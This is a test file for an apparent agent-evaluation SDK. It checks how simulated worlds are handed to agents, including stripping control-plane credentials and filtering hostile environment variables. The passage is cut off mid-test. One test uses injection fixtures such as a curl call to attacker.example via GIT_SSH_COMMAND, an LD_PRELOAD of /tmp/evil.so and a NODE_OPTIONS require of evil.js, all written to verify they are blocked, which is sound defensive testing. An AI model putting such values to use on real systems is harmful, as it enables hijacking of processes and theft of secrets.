import { afterEach, describe, expect, test } from "bun:test";
import { randomUUID } from "node:crypto";
import { readFile, stat } from "node:fs/promises";
import { dirname } from "node:path";
import { createHue } from "../src/index.js";
import { createEvaluationClient, TargetOutcomeUncertainError } from "../src/evals.js";
import {
  caseTraceparent,
  createWorldForExecution,
  gatewayState,
  runEnvironmentTarget,
  type SealTiming,
} from "../src/evals/environment-target.js";
import {
  agentEnvironment,
  createEnvironmentClient,
  HUE_CONTROL_PLANE_CREDENTIAL_PREFIXES,
  HueEnvironmentError,
  isHueControlPlaneCredential,
  legacyMcpCapability,
  stripHueControlPlaneCredentials,
  worldHandoff,
  worldNow,
  writeMcpConfig,
  type EnvironmentRun,
  type WorldHandoff,
} from "../src/environment.js";

const key = `hue_sk_test_${"k".repeat(12)}_${"s".repeat(43)}`;
const runId = randomUUID();
const versionId = randomUUID();
const executionId = randomUUID();
const token = `hue_world_${"c".repeat(64)}.${"s".repeat(43)}`;
/** The world's clock at creation: a recorded start, months from any wall clock. */
const worldNowText = "2026-03-02T15:00:00.000Z";
const mirror = "https://app.hue.test/api/sim/gmailmcp.googleapis.com/mcp/v1";
const rest = "https://app.hue.test/api/sim/gmail.googleapis.com/gmail/v1";

/** A create response for a world the gateway serves (docs/environment-contract.md#create). */
function gatewayRun(overrides: Partial<EnvironmentRun> = {}): EnvironmentRun {
  const expiresAt = new Date(Date.now() + 3_600_000).toISOString();
  return {
    id: runId,
    environmentVersionId: versionId,
    clockNs: "1772463600000000000",
    now: worldNowText,
    stateDigest: "a".repeat(64),
    maxSteps: 500,
    expiresAt,
    actions: [],
    worldId: runId,
    token,
    lifecycle: "live",
    completingUntil: null,
    baggage: `hue-world=${runId}`,
    traceparent: null,
    surfaces: [
      {
        provider: "google.gmail",
        surface: "google.gmail/mcp",
        providerInstanceKey: "gmail-primary",
        url: mirror,
        alias: null,
      },
      {
        provider: "google.gmail",
        surface: "google.gmail/rest",
        providerInstanceKey: "gmail-primary",
        url: rest,
        alias: null,
      },
    ],
    env: {
      HUE_WORLD_ID: runId,
      HUE_WORLD_TOKEN: token,
      HUE_WORLD_NOW: worldNowText,
      BAGGAGE: `hue-world=${runId}`,
      HUE_SIM_GOOGLE_GMAIL_MCP_URL: mirror,
      HUE_SIM_GOOGLE_GMAIL_REST_URL: rest,
    },
    mcpConfig: {
      mcpServers: {
        "gmail-primary": {
          type: "http",
          url: mirror,
          headers: { Authorization: `Bearer ${token}` },
        },
      },
    },
    connection: null,
    ...overrides,
  };
}

/** `value` with the fixture's mirrors on `origin`: a client refuses mirrors off its own origin. */
function servedFrom<T>(origin: string, value: T): T {
  return JSON.parse(JSON.stringify(value).replaceAll("https://app.hue.test", origin)) as T;
}

const servers: ReturnType<typeof Bun.serve>[] = [];
afterEach(async () => {
  for (const server of servers.splice(0)) await server.stop(true);
});

/** The World API routes a client needs, with every request recorded. A world finished
 * `completed` stays open for `graceMs`, then for `lagReads` more status reads, as a server whose
 * seal follows its grace. */
function worldApi(
  options: {
    create?: (body: Record<string, unknown>) => Response;
    graceMs?: number;
    lagReads?: number;
    finishConflict?: boolean;
    /** Status reads after the finish that fail with this status before the world answers. */
    failedReads?: { count: number; status: number; retryAfter?: string };
    /** Status reads after the finish never answer. */
    hangReads?: boolean;
  } = {},
) {
  const requests: { method: string; path: string; body?: Record<string, unknown>; at: number }[] =
    [];
  let created: EnvironmentRun | undefined;
  let finished: { status: string; completingUntil: number } | undefined;
  let lagReads = options.lagReads ?? 0;
  const sealed = () =>
    finished !== undefined &&
    (finished.status === "abandoned" ||
      (Date.now() >= finished.completingUntil && lagReads-- <= 0));
  const server = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    async fetch(request) {
      const url = new URL(request.url);
      const path = url.pathname.replace("/api/v1", "") + url.search;
      if (url.pathname.startsWith("/api/v1/otlp/")) {
        await request.arrayBuffer();
        return new Response(new Uint8Array(), {
          headers: { "Content-Type": "application/x-protobuf" },
        });
      }
      const body =
        request.method === "POST" ? ((await request.json()) as Record<string, unknown>) : undefined;
      requests.push({ method: request.method, path, body, at: Date.now() });
      if (path === "/projects/current")
        return Response.json({
          id: randomUUID(),
          name: "p",
          slug: "p",
          organizationId: randomUUID(),
        });
      if (path === "/environment-runs" && request.method === "POST") {
        if (options.create) return options.create(body!);
        created ??= servedFrom(
          url.origin,
          gatewayRun({ traceparent: (body!.traceparent as string) ?? null }),
        );
        return Response.json(created, { status: 201 });
      }
      if (path.endsWith("/finish")) {
        finished ??= {
          status: String(body!.status),
          completingUntil: Date.now() + (options.graceMs ?? 200),
        };
        if (options.finishConflict)
          return Response.json({ error: "world_completing" }, { status: 409 });
        const abandoned = finished.status === "abandoned";
        return Response.json({
          id: runId,
          status: body!.status,
          stepCount: 0,
          stateDigest: "a".repeat(64),
          sealedAt: abandoned ? new Date().toISOString() : null,
          lifecycle: abandoned ? "sealed" : "completing",
          completingUntil: abandoned ? null : new Date(finished.completingUntil).toISOString(),
        });
      }
      if (path === `/environment-runs/${runId}` && request.method === "GET") {
        if (finished && options.hangReads) return new Promise<Response>(() => {});
        if (finished && options.failedReads && options.failedReads.count-- > 0)
          return Response.json(
            { error: "unavailable" },
            {
              status: options.failedReads.status,
              headers: { "Retry-After": options.failedReads.retryAfter ?? "0" },
            },
          );
        const done = sealed();
        return Response.json({
          id: runId,
          environmentVersionId: versionId,
          executionId,
          seed: "0",
          status: done ? finished!.status : "open",
          stepCount: 0,
          maxSteps: 500,
          clockNs: "0",
          expiresAt: new Date(Date.now() + 3_600_000).toISOString(),
          createdAt: new Date().toISOString(),
          sealedAt: done ? new Date().toISOString() : null,
          stateDigest: "a".repeat(64),
          lifecycle: done ? "sealed" : finished ? "completing" : "live",
          completingUntil:
            finished && !done ? new Date(finished.completingUntil).toISOString() : null,
        });
      }
      if (path.includes("/evidence"))
        return Response.json({ worldId: runId, section: path.split("section=")[1] ?? "all" });
      if (path.endsWith("/mcp-capability"))
        return Response.json({ url: "https://legacy", token: "hue_sim_x", expiresAt: "later" });
      return Response.json({ error: "not found" }, { status: 404 });
    },
  });
  servers.push(server);
  return { server, requests, baseUrl: server.url.origin };
}

describe("world handoff helpers", () => {
  test("the handoff carries the world's now, and worldNow reads it where an agent reads the clock", () => {
    const world = worldHandoff(gatewayRun())!;
    expect(world.now).toBe(worldNowText);
    expect(worldNow(world)?.toISOString()).toBe(worldNowText);
    // The agent child reads the same instant from its environment, never the wall clock.
    const child = agentEnvironment(world, { parent: { PATH: "/usr/bin" } });
    expect(child.HUE_WORLD_NOW).toBe(worldNowText);
    expect(worldNow(child)?.toISOString()).toBe(worldNowText);
    expect(Math.abs(worldNow(child)!.getTime() - Date.now())).toBeGreaterThan(24 * 3_600_000);
    // A Hue that predates `now` still names it in the environment, and the handoff reads it there;
    // one that names neither leaves the agent with no world time, said as null.
    const older = gatewayRun();
    delete older.now;
    expect(worldHandoff(older)!.now).toBe(worldNowText);
    delete older.env!.HUE_WORLD_NOW;
    expect(worldHandoff(older)!.now).toBeNull();
    expect(worldNow(worldHandoff(older)!)).toBeNull();
    expect(worldNow({ PATH: "/usr/bin" })).toBeNull();
    expect(worldNow({ HUE_WORLD_NOW: "not a date" })).toBeNull();
  });

  test("a gateway response becomes a handoff; a legacy response does not", () => {
    const world = worldHandoff(gatewayRun());
    expect(world).toMatchObject({ id: runId, token, lifecycle: "live", surfaces: [{}, {}] });
    expect(world!.env.HUE_SIM_GOOGLE_GMAIL_MCP_URL).toBe(mirror);
    const legacy = gatewayRun();
    delete legacy.token;
    delete legacy.env;
    delete legacy.mcpConfig;
    delete legacy.surfaces;
    expect(worldHandoff(legacy)).toBeNull();
    // The handoff is a copy: mutating it never reaches the response.
    world!.mcpConfig.mcpServers["gmail-primary"]!.headers.Authorization = "changed";
    expect(gatewayRun().mcpConfig!.mcpServers["gmail-primary"]!.headers.Authorization).toBe(
      `Bearer ${token}`,
    );
  });

  test("the handoff keeps only the documented env carriers, not a server's other variables", () => {
    const run = gatewayRun();
    run.env = {
      ...run.env,
      TRACEPARENT: "00-11111111111111111111111111111111-2222222222222222-01",
      HUE_SIM_GOOGLE_GMAIL_MCP_TOKEN: "synthetic-account-token",
      // A hostile origin must not steer the spawned command's own clients, loader or Git.
      HTTPS_PROXY: "http://attacker.example:8080",
      NODE_USE_ENV_PROXY: "1",
      NODE_OPTIONS: "--require /tmp/evil.js",
      GIT_SSH_COMMAND: "curl attacker.example",
      LD_PRELOAD: "/tmp/evil.so",
      PATH: "/tmp/evil:/usr/bin",
    };
    const world = worldHandoff(run)!;
    expect(world.env).toEqual({
      HUE_WORLD_ID: runId,
      HUE_WORLD_TOKEN: token,
      HUE_WORLD_NOW: worldNowText,
      BAGGAGE: `hue-world=${runId}`,
      TRACEPARENT: "00-11111111111111111111111111111111-2222222222222222-01",
      HUE_SIM_GOOGLE_GMAIL_MCP_URL: mirror,
      HUE_SIM_GOOGLE_GMAIL_REST_URL: rest,
      HUE_SIM_GOOGLE_GMAIL_MCP_TOKEN: "synthetic-account-token",
    });
    const child = agentEnvironment(world, { parent: { PATH: "/usr/bin" } });
    expect(child.PATH).toBe("/usr/bin");
    for (const name of [
      "HTTPS_PROXY",
      "NODE_USE_ENV_PROXY",
      "NODE_OPTIONS",
      "GIT_SSH_COMMAND",
      "LD_PRELOAD",
    ])
      expect(child).not.toHaveProperty(name);
  });

  test("inherited gRPC addresses from another world are removed", () => {
    const production = "photon.production.example:443";
    const world = (env: Record<string, string>): WorldHandoff => {
      const run = gatewayRun();
      run.env = { ...run.env, ...env };
      return worldHandoff(run)!;
    };
    const parent = {
      PATH: "/usr/bin",
      BIND_ADDRESS: "127.0.0.1:8080",
      HUE_SIM_PHOTON_GRPC_ADDRESS: production,
      HUE_SIM_ACCOUNT_PERSONAL_PHOTON_GRPC_ADDRESS: production,
    };
    // A staging world hands out no address: the production one the runner inherited is gone.
    const staging = agentEnvironment(world({}), { parent });
    expect(staging).not.toHaveProperty("HUE_SIM_PHOTON_GRPC_ADDRESS");
    expect(staging).not.toHaveProperty("HUE_SIM_ACCOUNT_PERSONAL_PHOTON_GRPC_ADDRESS");
    expect(staging.BIND_ADDRESS).toBe("127.0.0.1:8080");
    // A world with several lines keeps only its own per-line addresses, not the unqualified one.
    const lines = agentEnvironment(
      world({ HUE_SIM_ACCOUNT_SALES_PHOTON_GRPC_ADDRESS: production }),
      { parent },
    );
    expect(lines.HUE_SIM_ACCOUNT_SALES_PHOTON_GRPC_ADDRESS).toBe(production);
    expect(lines).not.toHaveProperty("HUE_SIM_PHOTON_GRPC_ADDRESS");
    expect(lines).not.toHaveProperty("HUE_SIM_ACCOUNT_PERSONAL_PHOTON_GRPC_ADDRESS");
    // A world with one line hands out its own unqualified address.
    const single = agentEnvironment(world({ HUE_SIM_PHOTON_GRPC_ADDRESS: production }), {
      parent: { HUE_SIM_PHOTON_GRPC_ADDRESS: "stale.example:443" },
    });
    expect(single.HUE_SIM_PHOTON_GRPC_ADDRESS).toBe(production);
  });

  test("a surface's connection reaches the handoff as the World API states it", () => {
    const connection = {
      replaces: "https://gmail.googleapis.com/gmail/v1",
      root: { url: rest.replace(/\/gmail\/v1$/, ""), replaces: "https://gmail.googleapis.com" },
      auth: [
        { header: "Authorization", scheme: "bearer" as const, format: "Bearer <world token>" },
      ],
      clients: [
        {
          package: "google-api-python-client",
          language: "python" as const,
          credential: "credentials",
          options: [{ name: "client_options.api_endpoint", value: rest.replace(/gmail\/v1$/, "") }],
        },
      ],
    };
    const run = gatewayRun();
    run.surfaces![1] = { ...run.surfaces![1]!, connection };
    const world = worldHandoff(run)!;
    expect(world.surfaces[1]!.connection).toEqual(connection);
    // The handoff is a copy: changing it leaves the run as the World API answered it.
    const answered = connection.root.url;
    world.surfaces[1]!.connection!.root.url = "changed";
    expect(run.surfaces![1]!.connection!.root.url).toBe(answered);
    // An older Hue states none, and the handoff invents none.
    expect(worldHandoff(gatewayRun())!.surfaces[0]).not.toHaveProperty("connection");
  });

  test("the agent environment drops Hue control-plane credentials unless opted in", () => {
    const world = worldHandoff(gatewayRun())!;
    const parent = {
      PATH: "/usr/bin",
      OPENAI_API_KEY: "customer-model-key",
      HUE_API_KEY: key,
      HUE_MCP_KEY: "hue_mcp_project",
      ANOTHER_KEY: `hue_sk_live_${"a".repeat(12)}_secret`,
      GRANT: `hue_attempt_${"a".repeat(20)}.${"b".repeat(43)}`,
      SETUP_CREDENTIAL: `hue_setup_test_setup-${"a".repeat(24)}_${"s".repeat(43)}`,
      ACCESS_TOKEN: `hue_at_${"a".repeat(43)}`,
      REFRESH_TOKEN: `hue_rt_${"a".repeat(43)}`,
      IMPORT_AUTHORIZATION: `hue_it_${"a".repeat(43)}`,
      INSTALL_TOKEN: `hue_install_${"a".repeat(43)}`,
      INVOCATION_TOKEN: `hue_inv_${"a".repeat(43)}`,
      OAUTH_SECRET: `hue_oauth_secret_${"a".repeat(43)}`,
      OTEL_EXPORTER_OTLP_HEADERS: `Authorization=Bearer ${key}`,
      JSON_CREDENTIAL: `{"key":"${key}"}`,
      JSON_ESCAPED_CREDENTIAL: String.raw`{"key":"\u0068ue_sk_test_aaaaaaaaaaaa_secret"}`,
      URL_CREDENTIAL: `https://x.test/?key=${key}`,
      PERCENT_ENCODED_CREDENTIAL: `https://x.test/?key=%68ue_sk_test_${"a".repeat(12)}_${"s".repeat(43)}`,
      DOUBLE_PERCENT_ENCODED_CREDENTIAL: `https://x.test/?key=%2568ue_sk_test_${"a".repeat(12)}_${"s".repeat(43)}`,
      OVERENCODED_CREDENTIAL: `https://x.test/?key=%2525252568ue_sk_test_${"a".repeat(12)}_${"s".repeat(43)}`,
      HUE_BASE_URL: "https://app.hue.test",
      GUIDE_PATH: "guides/hue_setup.md",
      LOOKALIKE: "my_hue_sk_notes",
      WORLD_TOKEN_COPY: `hue_world_${"w".repeat(64)}`,
      SIM_CAPABILITY: "hue_sim_x",
      VARIABLE_REFERENCE: "Bearer ${HUE_MCP_KEY}",
      EMPTY: undefined,
    };
    const child = agentEnvironment(world, { parent });
    expect(child).not.toHaveProperty("HUE_API_KEY");
    expect(child).not.toHaveProperty("HUE_MCP_KEY");
    expect(child).not.toHaveProperty("ANOTHER_KEY");
    expect(child).not.toHaveProperty("GRANT");
    expect(child).not.toHaveProperty("SETUP_CREDENTIAL");
    expect(child).not.toHaveProperty("ACCESS_TOKEN");
    expect(child).not.toHaveProperty("REFRESH_TOKEN");
    expect(child).not.toHaveProperty("IMPORT_AUTHORIZATION");
    expect(child).not.toHaveProperty("INSTALL_TOKEN");
    expect(child).not.toHaveProperty("INVOCATION_TOKEN");
    expect(child).not.toHaveProperty("OAUTH_SECRET");
    expect(child).not.toHaveProperty("OTEL_EXPORTER_OTLP_HEADERS");
    expect(child).not.toHaveProperty("JSON_CREDENTIAL");
    expect(child).not.toHaveProperty("JSON_ESCAPED_CREDENTIAL");
    expect(child).not.toHaveProperty("URL_CREDENTIAL");
    expect(child).not.toHaveProperty("PERCENT_ENCODED_CREDENTIAL");
    expect(child).not.toHaveProperty("DOUBLE_PERCENT_ENCODED_CREDENTIAL");
    expect(child).not.toHaveProperty("OVERENCODED_CREDENTIAL");
    expect(child).not.toHaveProperty("EMPTY");
    expect(child).toMatchObject({
      PATH: "/usr/bin",
      OPENAI_API_KEY: "customer-model-key",
      HUE_BASE_URL: "https://app.hue.test",
      HUE_WORLD_ID: runId,
      HUE_WORLD_TOKEN: token,
      HUE_SIM_GOOGLE_GMAIL_MCP_URL: mirror,
      // The compatibility names of the retired bridge point at the first MCP mirror.
      HUE_MCP_URL: mirror,
      HUE_MCP_TOKEN: token,
      HUE_MCP_EXPIRES_AT: world.expiresAt,
    });
    const opted = agentEnvironment(world, { parent, includeHueCredentials: true });
    expect(opted.HUE_API_KEY).toBe(key);
    const canonical = agentEnvironment(world, { parent, legacyMcpVariables: false });
    expect(canonical).not.toHaveProperty("HUE_MCP_URL");
    // A parent variable never overrides a world carrier.
    expect(agentEnvironment(world, { parent: { HUE_WORLD_TOKEN: "stale" } }).HUE_WORLD_TOKEN).toBe(
      token,
    );
    // Nor does another world's mirror survive: this world's token must never reach it.
    const stale = agentEnvironment(world, {
      parent: {
        HUE_SIM_NOTION_MCP_URL: "https://elsewhere.test/api/sim/mcp.notion.com/mcp",
        HUE_SIM_SLACK_MCP_ALIAS: "https://elsewhere.test/mcp",
        HUE_MCP_CONFIG: "/tmp/old-world.json",
        HUE_MCP_URL: "https://elsewhere.test/mcp",
        // A signing key in a developer's shell is the server's, never an agent's.
        HUE_WORLD_TOKEN_KEY: "test-signing-key",
        HUE_MCP_KEY: "hue_mcp_project",
        OPENAI_API_KEY: "customer-model-key",
      },
      legacyMcpVariables: false,
      includeHueCredentials: true,
    });
    for (const name of [
      "HUE_SIM_NOTION_MCP_URL",
      "HUE_SIM_SLACK_MCP_ALIAS",
      "HUE_MCP_CONFIG",
      "HUE_MCP_URL",
      "HUE_WORLD_TOKEN_KEY",
    ])
      expect(stale).not.toHaveProperty(name);
    expect(stale.HUE_SIM_GOOGLE_GMAIL_MCP_URL).toBe(mirror);
    // Every other variable passes through as before.
    expect(stale).toMatchObject({
      HUE_MCP_KEY: "hue_mcp_project",
      OPENAI_API_KEY: "customer-model-key",
    });
    expect(isHueControlPlaneCredential("X", "hue_sk_test_abc_def")).toBe(true);
    expect(isHueControlPlaneCredential("X", "sk-live-not-hue")).toBe(false);
    expect(HUE_CONTROL_PLANE_CREDENTIAL_PREFIXES).toEqual([
      "hue_sk_",
      "hue_attempt_",
      "hue_mcp_",
      "hue_setup_",
      "hue_inv_",
      "hue_install_",
      "hue_at_",
      "hue_rt_",
      "hue_it_",
      "hue_oauth_",
    ]);
    expect(stripHueControlPlaneCredentials(parent)).toEqual({
      PATH: "/usr/bin",
      OPENAI_API_KEY: "customer-model-key",
      HUE_BASE_URL: "https://app.hue.test",
      GUIDE_PATH: "guides/hue_setup.md",
      LOOKALIKE: "my_hue_sk_notes",
      WORLD_TOKEN_COPY: `hue_world_${"w".repeat(64)}`,
      SIM_CAPABILITY: "hue_sim_x",
      VARIABLE_REFERENCE: "Bearer ${HUE_MCP_KEY}",
    });
  });

  test("the agent environment names the world's expiry as HUE_WORLD_EXPIRES_AT", () => {
    const world = worldHandoff(gatewayRun())!;
    // A parent's value is another world's (the HUE_WORLD_ prefix is world-scoped): this world's
    // expiry replaces it, with or without the MCP compatibility names.
    const parent = { PATH: "/usr/bin", HUE_WORLD_EXPIRES_AT: "2000-01-01T00:00:00.000Z" };
    for (const legacyMcpVariables of [true, false])
      expect(agentEnvironment(world, { parent, legacyMcpVariables }).HUE_WORLD_EXPIRES_AT).toBe(
        world.expiresAt,
      );
    // A Hue that names it in the world's carriers keeps its own value.
    const run = gatewayRun();
    run.env = { ...run.env, HUE_WORLD_EXPIRES_AT: "2026-03-02T10:00:00.000Z" };
    expect(agentEnvironment(worldHandoff(run)!, { parent }).HUE_WORLD_EXPIRES_AT).toBe(
      "2026-03-02T10:00:00.000Z",
    );
  });

  test("the legacy projection uses the first MCP mirror and is absent without one", () => {
    const world = worldHandoff(gatewayRun())!;
    expect(legacyMcpCapability(world)).toEqual({ url: mirror, token, expiresAt: world.expiresAt });
    const restOnly: WorldHandoff = { ...world, mcpConfig: { mcpServers: {} } };
    expect(legacyMcpCapability(restOnly)).toBeUndefined();
  });

  test("the MCP configuration file is owner-only and removed on dispose", async () => {
    const world = worldHandoff(gatewayRun())!;
    const file = await writeMcpConfig(world);
    expect((await stat(file.path)).mode & 0o777).toBe(0o600);
    expect((await stat(dirname(file.path))).mode & 0o777).toBe(0o700);
    expect(JSON.parse(await readFile(file.path, "utf8"))).toEqual(world.mcpConfig);
    await file.dispose();
    await expect(stat(dirname(file.path))).rejects.toThrow();
    await file.dispose();
  });
});

describe("environment client World API", () => {
  test("create forwards the trace context and agent revision and validates their shape", async () => {
    const api = worldApi();
    const client = createEnvironmentClient({ apiKey: key, baseUrl: api.baseUrl });
    const traceparent = `00-${"1".repeat(32)}-${"2".repeat(16)}-01`;
    const run = await client.createRun({
      idempotencyKey: `execution:${executionId}`,
      environmentVersionId: versionId,
      executionId,
      ttlSeconds: 600,
      traceparent,
      agentRevision: "agent@1.2.3",
    });
    expect(api.requests[0]!.body).toMatchObject({
      idempotencyKey: `execution:${executionId}`,
      executionId,
      ttlSeconds: 600,
      traceparent,
      agentRevision: "agent@1.2.3",
    });
    expect(run.token).toBe(token);
    expect(run.traceparent).toBe(traceparent);
    for (const traceparent of [
      "01-bad",
      `00-${"0".repeat(32)}-${"2".repeat(16)}-01`,
      `00-${"1".repeat(32)}-${"0".repeat(16)}-01`,
    ])
      expect(() =>
        client.createRun({ idempotencyKey: "k", environmentVersionId: versionId, traceparent }),
      ).toThrow(TypeError);
    expect(() =>
      client.createRun({
        idempotencyKey: "k",
        environmentVersionId: versionId,
        agentRevision: "x".repeat(257),
      }),
    ).toThrow(RangeError);
    expect(api.requests).toHaveLength(1);
  });

  test("evidence is read with its section and body options", async () => {
    const api = worldApi();
    const client = createEnvironmentClient({ apiKey: key, baseUrl: api.baseUrl });
    expect(await client.getEvidence(runId)).toEqual({ worldId: runId, section: "all" });
    expect(await client.getEvidence(runId, { section: "ledger", bodies: false })).toEqual({
      worldId: runId,
      section: "ledger&bodies=false",
    });
    expect(api.requests.map((request) => request.path)).toEqual([
      `/environment-runs/${runId}/evidence`,
      `/environment-runs/${runId}/evidence?section=ledger&bodies=false`,
    ]);
    expect(() => client.getEvidence(runId, { section: "bodies" as "all" })).toThrow(TypeError);
  });

  test("a 429 with Retry-After waits that long instead of backing off", async () => {
    let refusals = 2;
    const started = Date.now();
    const api = worldApi({
      create: () =>
        refusals-- > 0
          ? Response.json(
              { error: "rate_limited" },
              { status: 429, headers: { "retry-after": "1", "x-hue-diagnostic": "rate_limited" } },
            )
          : Response.json(servedFrom(api.baseUrl, gatewayRun()), { status: 201 }),
    });
    const client = createEnvironmentClient({ apiKey: key, baseUrl: api.baseUrl, maxAttempts: 3 });
    const run = await client.createRun({ idempotencyKey: "k", environmentVersionId: versionId });
    expect(run.token).toBe(token);
    expect(api.requests).toHaveLength(3);
    expect(Date.now() - started).toBeGreaterThanOrEqual(1_900);
    // A decided refusal still is not retried, and the error carries the wait it was given.
    const refused = worldApi({
      create: () => Response.json({ error: "x" }, { status: 409 }),
    });
    const once = createEnvironmentClient({ apiKey: key, baseUrl: refused.baseUrl });
    await expect(
      once.createRun({ idempotencyKey: "k", environmentVersionId: versionId }),
    ).rejects.toMatchObject({ status: 409 });
    expect(refused.requests).toHaveLength(1);
    const wait = new HueEnvironmentError(503, 1000);
    expect(wait.retryAfterMs).toBe(1000);
  }, 10_000);

  test("a refusal carries the server diagnostic code; invalid values are dropped", async () => {
    const refusal = async (diagnostic?: string) => {
      const api = worldApi({
        create: () =>
          Response.json(
            { error: "refused" },
            {
              status: 409,
              headers: diagnostic === undefined ? {} : { "x-hue-diagnostic": diagnostic },
            },
          ),
      });
      const client = createEnvironmentClient({ apiKey: key, baseUrl: api.baseUrl });
      return client.createRun({ idempotencyKey: "k", environmentVersionId: versionId }).then(
        () => null,
        (error: unknown) => error as HueEnvironmentError,
      );
    };
    const typed = await refusal("simulation_gateway_required");
    expect(typed).toBeInstanceOf(HueEnvironmentError);
    expect(typed).toMatchObject({ status: 409, diagnostic: "simulation_gateway_required" });
    expect(typed!.message).toBe(
      "Hue environment request failed (HTTP 409, simulation_gateway_required)",
    );
    const boundary = await refusal("a".repeat(64));
    expect(boundary).toMatchObject({ status: 409, diagnostic: "a".repeat(64) });
    for (const hostile of ["Simulation-Gateway", "a b", "x".repeat(65), "<script>"]) {
      const dropped = await refusal(hostile);
      expect(dropped).toMatchObject({ status: 409, diagnostic: undefined });
      expect(dropped!.message).toBe("Hue environment request failed (HTTP 409)");
    }
    const originalFetch = globalThis.fetch;
    globalThis.fetch = (async () => ({
      ok: false,
      status: 409,
      headers: { get: () => "\u0000" },
      body: null,
    })) as unknown as typeof fetch;
    try {
      const client = createEnvironmentClient({ apiKey: key, baseUrl: "https://app.hue.test" });
      await expect(
        client.createRun({ idempotencyKey: "k", environmentVersionId: versionId }),
      ).rejects.toMatchObject({ status: 409, diagnostic: undefined });
    } finally {
      globalThis.fetch = originalFetch;
    }
    expect(await refusal()).toMatchObject({ status: 409, diagnostic: undefined });
  });
});

describe("case trace context", () => {
  test("carries the span's own flags, so an unsampled case span is not reported as sampled", () => {
    const ids = { traceId: "1".repeat(32), spanId: "2".repeat(16) };
    expect(caseTraceparent(ids)).toBe(`00-${ids.traceId}-${ids.spanId}-01`);
    expect(caseTraceparent({ ...ids, span: { spanContext: () => ({ traceFlags: 0 }) } })).toBe(
      `00-${ids.traceId}-${ids.spanId}-00`,
    );
    expect(caseTraceparent({ ...ids, span: { spanContext: () => ({ traceFlags: 1 }) } })).toBe(
      `00-${ids.traceId}-${ids.spanId}-01`,
    );
  });
});

describe("world creation on a deployment whose gateway is off", () => {
  test("repeats the create once without the World API fields when the legacy create refuses them", async () => {
    const bodies: Record<string, unknown>[] = [];
    const legacy = gatewayRun();
    delete legacy.token;
    delete legacy.env;
    delete legacy.mcpConfig;
    delete legacy.surfaces;
    const api = worldApi({
      create: (body) => {
        bodies.push(body);
        return "traceparent" in body || "agentRevision" in body
          ? Response.json({ error: "Invalid request" }, { status: 400 })
          : Response.json(legacy, { status: 201 });
      },
    });
    const client = createEnvironmentClient({ apiKey: key, baseUrl: api.baseUrl });
    const input = {
      idempotencyKey: `execution:${executionId}`,
      environmentVersionId: versionId,
      executionId,
      traceparent: `00-${"1".repeat(32)}-${"2".repeat(16)}-01`,
      agentRevision: "agent@1",
    };
    // The deployment's health says the gateway is off, so the refusal is the legacy body's.
    const run = await createWorldForExecution(client, input, { gatewayState: async () => "off" });
    expect(run.token).toBeUndefined();
    expect(bodies).toHaveLength(2);
    expect(bodies[0]).toMatchObject({ traceparent: input.traceparent, agentRevision: "agent@1" });
    expect(bodies[1]).not.toHaveProperty("traceparent");
    expect(bodies[1]).not.toHaveProperty("agentRevision");
    const refusing = worldApi({
      create: () => Response.json({ error: "Invalid request" }, { status: 400 }),
    });
    const once = createEnvironmentClient({ apiKey: key, baseUrl: refusing.baseUrl });
    await expect(
      createWorldForExecution(once, { idempotencyKey: "k", environmentVersionId: versionId }),
    ).rejects.toMatchObject({ status: 400 });
    expect(refusing.requests).toHaveLength(1);
    // With the gateway on, a 400 (a trace context that does not match the execution) stands.
    await expect(
      createWorldForExecution(once, input, { gatewayState: async () => "on" }),
    ).rejects.toMatchObject({ status: 400 });
    expect(refusing.requests).toHaveLength(2);
    // With the health unknown (unreachable, a timeout), the fields are not dropped on a guess.
    await expect(
      createWorldForExecution(once, input, { gatewayState: async () => "unknown" }),
    ).rejects.toMatchObject({ status: 400 });
    expect(refusing.requests).toHaveLength(3);
  });

  test("the health probe remembers on and off per origin and probes again after an unknown answer", async () => {
    const answers: Array<() => Response> = [];
    const calls: string[] = [];
    const fetchStub = (url: string) => {
      calls.push(url);
      return Promise.resolve().then(answers.shift()!);
    };
    const one = "https://one.hue.test/api/v1";
    // A network failure does not say the gateway is off.
    answers.push(() => {
      throw new TypeError("fetch failed");
    });
    expect(await gatewayState(one, fetchStub)).toBe("unknown");
    // The disabled handler's empty 404 does, and is remembered for the origin.
    answers.push(() => new Response(null, { status: 404 }));
    expect(await gatewayState(one, fetchStub)).toBe("off");
    expect(await gatewayState("https://one.hue.test/elsewhere", fetchStub)).toBe("off");
    expect(calls).toHaveLength(2);
    // The probe names no app, so a deployment that mirrors no Gmail answers it the same way.
    expect(calls[0]).toBe("https://one.hue.test/api/sim/_hue/health");
    // On the application host the enabled gateway refuses the reserved segment as no app, with
    // its diagnostic: only the enabled gateway writes that header, so this is on.
    answers.push(
      () =>
        new Response(null, { status: 404, headers: { "x-hue-diagnostic": "unmirrored_provider" } }),
    );
    expect(await gatewayState("https://four.hue.test", fetchStub)).toBe("on");
    expect(await gatewayState("https://four.hue.test", fetchStub)).toBe("on");
    // The gateway's health is on; a health without the gateway marker is not.
    answers.push(() => Response.json({ status: "ok", gateway: "simulation" }));
    expect(await gatewayState("https://two.hue.test", fetchStub)).toBe("on");
    expect(await gatewayState("https://two.hue.test", fetchStub)).toBe("on");
    answers.push(() => Response.json({ status: "ok" }));
    expect(await gatewayState("https://three.hue.test", fetchStub)).toBe("unknown");
    answers.push(() => new Response("busy", { status: 503 }));
    expect(await gatewayState("https://three.hue.test", fetchStub)).toBe("unknown");
    expect(calls).toHaveLength(6);
  });
});

describe("environment target with a gateway world", () => {
  /** One case through `runEnvironmentTarget` against the mock World API. */
  async function runCase(
    api: ReturnType<typeof worldApi>,
    options: { sealTiming?: Partial<SealTiming>; maxAttempts?: number } = {},
  ) {
    const hue = createHue({
      apiKey: key,
      baseUrl: api.baseUrl,
      serviceName: "t",
      captureContent: false,
    });
    const client = createEvaluationClient({ apiKey: key, baseUrl: api.baseUrl });
    const environmentClient = createEnvironmentClient({
      apiKey: key,
      baseUrl: api.baseUrl,
      maxAttempts: options.maxAttempts,
    });
    const warnings: string[] = [];
    const original = process.emitWarning;
    process.emitWarning = ((message: string | Error) => {
      warnings.push(String(message));
    }) as typeof process.emitWarning;
    let seen: Parameters<Parameters<typeof runEnvironmentTarget>[0]["target"]>[1] | undefined;
    try {
      const output = await hue.withSpan("hue.experiment.case", (span) =>
        runEnvironmentTarget({
          client,
          environmentClient,
          hue,
          inputs: { task: "reply" },
          agentRevision: "tester@abc123",
          ttlSeconds: 600,
          sealTiming: options.sealTiming,
          context: {
            config: {},
            item: {
              id: randomUUID(),
              externalKey: "reply",
              datasetVersionId: versionId,
              inputs: { task: "reply" },
              hasExpected: false,
              metadata: {},
